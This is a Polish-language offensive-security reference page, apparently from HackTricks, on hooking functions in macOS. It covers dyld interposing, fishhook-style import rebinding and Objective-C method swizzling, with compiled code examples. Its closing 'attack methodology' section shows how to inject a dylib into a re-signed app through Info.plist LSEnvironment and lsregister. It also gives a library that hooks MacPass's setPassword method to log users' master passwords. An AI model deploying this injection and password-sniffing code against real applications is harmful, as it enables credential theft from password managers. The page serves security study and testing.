# <span class="translation-source-anchor" id="macos-function-hooking"></span>Hookowanie funkcji w macOS

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="function-interposing"></span>Przechwytywanie funkcji

Utwórz **dylib** z sekcją **`__interpose` (`__DATA___interpose`)** (lub sekcją oznaczoną flagą **`S_INTERPOSING`**), zawierającą krotki **wskaźników do funkcji** wskazujących na **oryginalne** i **zastępcze** funkcje.

Następnie **wstrzyknij** dylib za pomocą **`DYLD_INSERT_LIBRARIES`** (przechwytywanie musi nastąpić przed załadowaniem głównej aplikacji). Oczywiście [**ograniczenia** dotyczące użycia **`DYLD_INSERT_LIBRARIES`** mają tu również zastosowanie](macos-library-injection/index.html#check-restrictions).

### <span class="translation-source-anchor" id="interpose-printf"></span>Przechwytywanie printf

{{#tabs}}
{{#tab name="interpose.c"}}

```c:interpose.c" overflow="wrap
// gcc -dynamiclib interpose.c -o interpose.dylib
#include <stdio.h>
#include <stdarg.h>

int my_printf(const char *format, ...) {
    //va_list args;
    //va_start(args, format);
    //int ret = vprintf(format, args);
    //va_end(args);

    int ret = printf("Hello from interpose\n");
    return ret;
}

__attribute__((used)) static struct { const void *replacement; const void *replacee; } _interpose_printf
__attribute__ ((section ("__DATA,__interpose"))) = { (const void *)(unsigned long)&my_printf, (const void *)(unsigned long)&printf };
```

{{#endtab}}

{{#tab name="hello.c"}}

```c
//gcc hello.c -o hello
#include <stdio.h>

int main() {
    printf("Hello World!\n");
    return 0;
}
```

{{#endtab}}

{{#tab name="interpose2.c"}}

```c
// Just another way to define an interpose
// gcc -dynamiclib interpose2.c -o interpose2.dylib

#include <stdio.h>

#define DYLD_INTERPOSE(_replacement, _replacee) \
    __attribute__((used)) static struct { \
        const void* replacement; \
        const void* replacee; \
    } _interpose_##_replacee __attribute__ ((section("__DATA, __interpose"))) = { \
        (const void*) (unsigned long) &_replacement, \
        (const void*) (unsigned long) &_replacee \
    };

int my_printf(const char *format, ...)
{
    int ret = printf("Hello from interpose\n");
    return ret;
}

DYLD_INTERPOSE(my_printf,printf);
```

{{#endtab}}
{{#endtabs}}

```bash
DYLD_INSERT_LIBRARIES=./interpose.dylib ./hello
Hello from interpose

DYLD_INSERT_LIBRARIES=./interpose2.dylib ./hello
Hello from interpose
```

> [!WARNING]
> Zmienna środowiskowa **`DYLD_PRINT_INTERPOSING`** może służyć do debugowania przechwytywania; wypisuje ona przebieg tego procesu.

Warto też pamiętać, że **przechwytywanie odbywa się między procesem a załadowanymi bibliotekami** i nie działa z pamięcią podręczną bibliotek współdzielonych.

### <span class="translation-source-anchor" id="dynamic-interposing"></span>Dynamiczne przechwytywanie

Możliwe jest również dynamiczne przechwycenie funkcji za pomocą funkcji **`dyld_dynamic_interpose`**. Pozwala to **programowo** przechwycić funkcję w **czasie działania** , zamiast robić to wyłącznie od **samego początku**.

Wystarczy wskazać **krotki** opisujące **funkcję do zastąpienia i funkcję zastępczą** .

```c
struct dyld_interpose_tuple {
    const void* replacement;
    const void* replacee;
};
extern void dyld_dynamic_interpose(const struct mach_header* mh,
        const struct dyld_interpose_tuple array[], size_t count);
```

### <span class="translation-source-anchor" id="import-table-rebinding-fishhook-style"></span>Podmiana wpisów w tablicy importów (w stylu fishhook)

Jeśli masz już możliwość wykonywania kodu **wewnątrz procesu** i chcesz przechwycić **importowaną funkcję C** bez ponownego uruchamiania programu docelowego, bardzo często stosowaną techniką jest **podmiana symboli** (spopularyzowana przez **`fishhook`**).

Zamiast używać sekcji **`__interpose`** , ta technika przegląda metadane Mach-O (`__LINKEDIT` -> tablica symboli pośrednich -> `__la_symbol_ptr` / `__nl_symbol_ptr`) i **nadpisuje wpis importu** używany przez bieżący obraz. Jest to bardzo przydatne do przechwytywania funkcji w **już działającym** procesie lub do przechwycenia funkcji tylko w **jednym obrazie** za pomocą **`rebind_symbols_image`**.<sup>[[2]](#references)</sup>

> [!TIP]
> Ma to wpływ tylko na wywołania, które rzeczywiście przechodzą przez **wskaźnik importu**. Jeśli funkcja docelowa jest **wywoływana bezpośrednio w tym samym obrazie**, nie ma wpisu importu do zmiany, więc ta technika nie wykryje takiego miejsca wywołania.

```c
// clang -dynamiclib fishhook_demo.c fishhook.c -o fishhook_demo.dylib
#include <stdio.h>
#include <unistd.h>
#include "fishhook.h"

static int (*real_close)(int);

int hooked_close(int fd) {
    fprintf(stderr, "[+] close(%d)\n", fd);
    return real_close(fd);
}

__attribute__((constructor))
static void install(void) {
    struct rebinding rb = {"close", hooked_close, (void *)&real_close};
    rebind_symbols(&rb, 1);
}
```

```bash
DYLD_INSERT_LIBRARIES=./fishhook_demo.dylib ./hello
```

W nowszych wersjach macOS wiele celów podmiany nie znajduje się już na zapisywalnych stronach **`__DATA`** . Mechanizmy podmiany zwykle muszą tymczasowo zmienić uprawnienia **`__DATA_CONST`** na zapisywalne, zanim zmodyfikują wskaźnik. Ponadto na układach Apple Silicon / **`arm64e`** należy spodziewać się uwierzytelnionych wskaźników i dodatkowego poziomu pośredniego w **`__AUTH_CONST.__auth_got`**, więc mechanizm podmiany przeszukujący tylko klasyczne sekcje wskaźników symboli lazy/non-lazy może pominąć niektóre miejsca wywołań.<sup>[[3]](#references)</sup>

> [!CAUTION]
> ABI **`arm64e`** wykorzystuje **uwierzytelnianie wskaźników (PAC)** dla wielu wskaźników do funkcji. Bezkrytyczne zapisywanie wskaźników, które działało na procesorach Intel, może spowodować błędne działanie miejsca wywołania na Apple Silicon. Pisząc własny mechanizm podmiany lub przechwytywania inline, przygotuj się na użycie funkcji pomocniczych **`<ptrauth.h>`** , takich jak **`ptrauth_sign_unauthenticated`** lub **`ptrauth_auth_and_resign`** , a następnie przeprowadź testy na celach **`arm64e`** .

Więcej informacji o **`__AUTH`**, **`__AUTH_CONST`** i **`__auth_got`** znajdziesz na [tej stronie](../macos-apps-inspecting-debugging-and-fuzzing/objects-in-memory.md).

## <span class="translation-source-anchor" id="method-swizzling"></span>Podmiana implementacji metod

W Objective-C wywołanie metody wygląda tak: **`[myClassInstance nameOfTheMethodFirstParam:param1 secondParam:param2]`**

Potrzebne są **obiekt**, **metoda** i **parametry**. Wywołanie metody powoduje wysłanie **komunikatu** za pomocą funkcji **`objc_msgSend`**: `int i = ((int (*)(id, SEL, NSString *, NSString *))objc_msgSend)(someObject, @selector(method1p1:p2:), value1, value2);`

Obiektem jest **`someObject`**, metodą **`@selector(method1p1:p2:)`** , a argumentami są **value1** i **value2**.

Podążając za strukturami obiektów, można dotrzeć do **tablicy metod** , w której **nazwy** i **wskaźniki** do kodu metod są **zlokalizowane**.<sup>[[1]](#references)</sup>

> [!CAUTION]
> Zwróć uwagę, że ponieważ dostęp do metod i klas odbywa się na podstawie ich nazw, informacje te są przechowywane w pliku binarnym, więc można je pobrać za pomocą `otool -ov </path/bin>` lub [`class-dump </path/bin>`](https://github.com/nygard/class-dump)

### <span class="translation-source-anchor" id="accessing-the-raw-methods"></span>Dostęp do metod niskiego poziomu

Można uzyskać informacje o metodach, takie jak nazwa, liczba parametrów czy adres, jak w poniższym przykładzie:

```objectivec
// gcc -framework Foundation test.m -o test

#import <Foundation/Foundation.h>
#import <objc/runtime.h>
#import <objc/message.h>

int main() {
    // Get class of the variable
    NSString* str = @"This is an example";
    Class strClass = [str class];
    NSLog(@"str's Class name: %s", class_getName(strClass));

    // Get parent class of a class
    Class strSuper = class_getSuperclass(strClass);
    NSLog(@"Superclass name: %@",NSStringFromClass(strSuper));

    // Get information about a method
    SEL sel = @selector(length);
    NSLog(@"Selector name: %@", NSStringFromSelector(sel));
    Method m = class_getInstanceMethod(strClass,sel);
    NSLog(@"Number of arguments: %d", method_getNumberOfArguments(m));
    NSLog(@"Implementation address: 0x%lx", (unsigned long)method_getImplementation(m));

    // Iterate through the class hierarchy
    NSLog(@"Listing methods:");
    Class currentClass = strClass;
    while (currentClass != NULL) {
        unsigned int inheritedMethodCount = 0;
        Method* inheritedMethods = class_copyMethodList(currentClass, &inheritedMethodCount);

        NSLog(@"Number of inherited methods in %s: %u", class_getName(currentClass), inheritedMethodCount);

        for (unsigned int i = 0; i < inheritedMethodCount; i++) {
            Method method = inheritedMethods[i];
            SEL selector = method_getName(method);
            const char* methodName = sel_getName(selector);
            unsigned long address = (unsigned long)method_getImplementation(m);
            NSLog(@"Inherited method name: %s (0x%lx)", methodName, address);
        }

        // Free the memory allocated by class_copyMethodList
        free(inheritedMethods);
        currentClass = class_getSuperclass(currentClass);
    }

    // Other ways to call uppercaseString method
    if([str respondsToSelector:@selector(uppercaseString)]) {
        NSString *uppercaseString = [str performSelector:@selector(uppercaseString)];
        NSLog(@"Uppercase string: %@", uppercaseString);
    }

    // Using objc_msgSend directly
    NSString *uppercaseString2 = ((NSString *(*)(id, SEL))objc_msgSend)(str, @selector(uppercaseString));
    NSLog(@"Uppercase string: %@", uppercaseString2);

    // Calling the address directly
    IMP imp = method_getImplementation(class_getInstanceMethod(strClass, @selector(uppercaseString))); // Get the function address
    NSString *(*callImp)(id,SEL) = (typeof(callImp))imp; // Generates a function capable to method from imp
    NSString *uppercaseString3 = callImp(str,@selector(uppercaseString)); // Call the method
    NSLog(@"Uppercase string: %@", uppercaseString3);

    return 0;
}
```

### <span class="translation-source-anchor" id="method-swizzling-with-method_exchangeimplementations"></span>Podmiana implementacji metod za pomocą method_exchangeImplementations

Funkcja **`method_exchangeImplementations`** pozwala **zmienić** **adres** **implementacji** **jednej funkcji na drugą**.

> [!CAUTION]
> W takim przypadku wywołanie funkcji powoduje **wykonanie tej drugiej**.

```objectivec
//gcc -framework Foundation swizzle_str.m -o swizzle_str

#import <Foundation/Foundation.h>
#import <objc/runtime.h>


// Create a new category for NSString with the method to execute
@interface NSString (SwizzleString)

- (NSString *)swizzledSubstringFromIndex:(NSUInteger)from;

@end

@implementation NSString (SwizzleString)

- (NSString *)swizzledSubstringFromIndex:(NSUInteger)from {
    NSLog(@"Custom implementation of substringFromIndex:");

    // Call the original method
    return [self swizzledSubstringFromIndex:from];
}

@end

int main(int argc, const char * argv[]) {
    // Perform method swizzling
    Method originalMethod = class_getInstanceMethod([NSString class], @selector(substringFromIndex:));
    Method swizzledMethod = class_getInstanceMethod([NSString class], @selector(swizzledSubstringFromIndex:));
    method_exchangeImplementations(originalMethod, swizzledMethod);

    // We changed the address of one method for the other
    // Now when the method substringFromIndex is called, what is really called is swizzledSubstringFromIndex
    // And when swizzledSubstringFromIndex is called, substringFromIndex is really called

    // Example usage
    NSString *myString = @"Hello, World!";
    NSString *subString = [myString substringFromIndex:7];
    NSLog(@"Substring: %@", subString);

    return 0;
}
```

> [!WARNING]
> W takim przypadku, jeśli **kod implementacji oryginalnej** metody **weryfikuje** **nazwę** **metody** , może **wykryć** tę podmianę implementacji i zapobiec jej działaniu.
>
> Poniższa technika nie ma tego ograniczenia.

### <span class="translation-source-anchor" id="method-swizzling-with-method_setimplementation"></span>Podmiana implementacji metod za pomocą method_setImplementation

Poprzedni sposób jest dziwny, ponieważ zmieniasz implementacje dwóch metod, zamieniając je miejscami. Za pomocą funkcji **`method_setImplementation`** możesz **zmienić** **implementację** **metody na implementację innej**.

Pamiętaj tylko, aby **zapisać adres implementacji oryginalnej metody** , jeśli zamierzasz wywołać ją z nowej implementacji — zrób to przed nadpisaniem, ponieważ później znacznie trudniej będzie znaleźć ten adres.

```objectivec
#import <Foundation/Foundation.h>
#import <objc/runtime.h>
#import <objc/message.h>

static IMP original_substringFromIndex = NULL;

@interface NSString (Swizzlestring)

- (NSString *)swizzledSubstringFromIndex:(NSUInteger)from;

@end

@implementation NSString (Swizzlestring)

- (NSString *)swizzledSubstringFromIndex:(NSUInteger)from {
    NSLog(@"Custom implementation of substringFromIndex:");

    // Call the original implementation using objc_msgSendSuper
    return ((NSString *(*)(id, SEL, NSUInteger))original_substringFromIndex)(self, _cmd, from);
}

@end

int main(int argc, const char * argv[]) {
    @autoreleasepool {
        // Get the class of the target method
        Class stringClass = [NSString class];

        // Get the swizzled and original methods
        Method originalMethod = class_getInstanceMethod(stringClass, @selector(substringFromIndex:));

        // Get the function pointer to the swizzled method's implementation
        IMP swizzledIMP = method_getImplementation(class_getInstanceMethod(stringClass, @selector(swizzledSubstringFromIndex:)));

        // Swap the implementations
        // It return the now overwritten implementation of the original method to store it
        original_substringFromIndex = method_setImplementation(originalMethod, swizzledIMP);

        // Example usage
        NSString *myString = @"Hello, World!";
        NSString *subString = [myString substringFromIndex:7];
        NSLog(@"Substring: %@", subString);

        // Set the original implementation back
        method_setImplementation(originalMethod, original_substringFromIndex);

        return 0;
    }
}
```

## <span class="translation-source-anchor" id="hooking-attack-methodology"></span>Metodologia ataku polegającego na hookowaniu

Na tej stronie omówiono różne sposoby hookowania funkcji. Wymagały one jednak **uruchomienia kodu wewnątrz atakowanego procesu**.

Aby to zrobić, najłatwiej wstrzyknąć [Dyld za pomocą zmiennych środowiskowych lub przechwytywania](macos-library-injection/macos-dyld-hijacking-and-dyld_insert_libraries.md). Można to jednak, jak sądzę, zrobić również za pomocą [wstrzykiwania dylib do procesu](macos-ipc-inter-process-communication/index.html#dylib-process-injection-via-task-port).

Obie opcje są jednak **ograniczone** do **niechronionych** plików binarnych/procesów. Zapoznaj się z opisem każdej techniki, aby dowiedzieć się więcej o jej ograniczeniach.

Atak polegający na przechwytywaniu funkcji jest jednak bardzo specyficzny: atakujący robi to, aby **wykraść poufne informacje z wnętrza procesu** (w przeciwnym razie przeprowadziłby po prostu atak polegający na wstrzyknięciu do procesu). Te poufne informacje mogą znajdować się w aplikacjach pobranych przez użytkownika, takich jak MacPass.

Wektor ataku polegałby więc na znalezieniu luki w zabezpieczeniach lub usunięciu podpisu aplikacji, a następnie wstrzyknięciu zmiennej środowiskowej **`DYLD_INSERT_LIBRARIES`** za pośrednictwem pliku Info.plist aplikacji przez dodanie czegoś takiego:

```xml
<key>LSEnvironment</key>
<dict>
    <key>DYLD_INSERT_LIBRARIES</key>
    <string>/Applications/Application.app/Contents/malicious.dylib</string>
</dict>
```

a następnie **ponownej rejestracji** aplikacji:

```bash
/System/Library/Frameworks/CoreServices.framework/Frameworks/LaunchServices.framework/Support/lsregister -f /Applications/Application.app
```

Dodaj do tej biblioteki kod przechwytujący, który wykradnie informacje: hasła, wiadomości...

> [!CAUTION]
> Pamiętaj, że w nowszych wersjach systemu macOS, jeśli **usuniesz podpis** pliku binarnego aplikacji, która została wcześniej uruchomiona, macOS **nie będzie już uruchamiać aplikacji** .

#### <span class="translation-source-anchor" id="library-example"></span>Przykładowa biblioteka

```objectivec
// gcc -dynamiclib -framework Foundation sniff.m -o sniff.dylib

// If you added env vars in the Info.plist don't forget to call lsregister as explained before

// Listen to the logs with something like:
// log stream --style syslog --predicate 'eventMessage CONTAINS[c] "Password"'

#include <Foundation/Foundation.h>
#import <objc/runtime.h>

// Here will be stored the real method (setPassword in this case) address
static IMP real_setPassword = NULL;

static BOOL custom_setPassword(id self, SEL _cmd, NSString* password, NSURL* keyFileURL)
{
    // Function that will log the password and call the original setPassword(pass, file_path) method
    NSLog(@"[+] Password is: %@", password);

    // After logging the password call the original method so nothing breaks.
    return ((BOOL (*)(id,SEL,NSString*, NSURL*))real_setPassword)(self, _cmd,  password, keyFileURL);
}

// Library constructor to execute
__attribute__((constructor))
static void customConstructor(int argc, const char **argv) {
    // Get the real method address to not lose it
    Class classMPDocument = NSClassFromString(@"MPDocument");
    Method real_Method = class_getInstanceMethod(classMPDocument, @selector(setPassword:keyFileURL:));

    // Make the original method setPassword call the fake implementation one
    IMP fake_IMP = (IMP)custom_setPassword;
    real_setPassword = method_setImplementation(real_Method, fake_IMP);
}
```

## <span class="translation-source-anchor" id="references"></span>Źródła

- [1] [Swizzling metod — NSHipster](https://nshipster.com/method-swizzling/)
- [2] [facebook/fishhook: biblioteka upraszczająca dynamiczne ponowne wiązanie symboli w plikach binarnych Mach-O](https://github.com/facebook/fishhook)
- [3] [Uwierzytelnianie wskaźników — dokumentacja Clang](https://clang.llvm.org/docs/PointerAuthentication.html)

{{#include ../../../banners/hacktricks-training.md}}


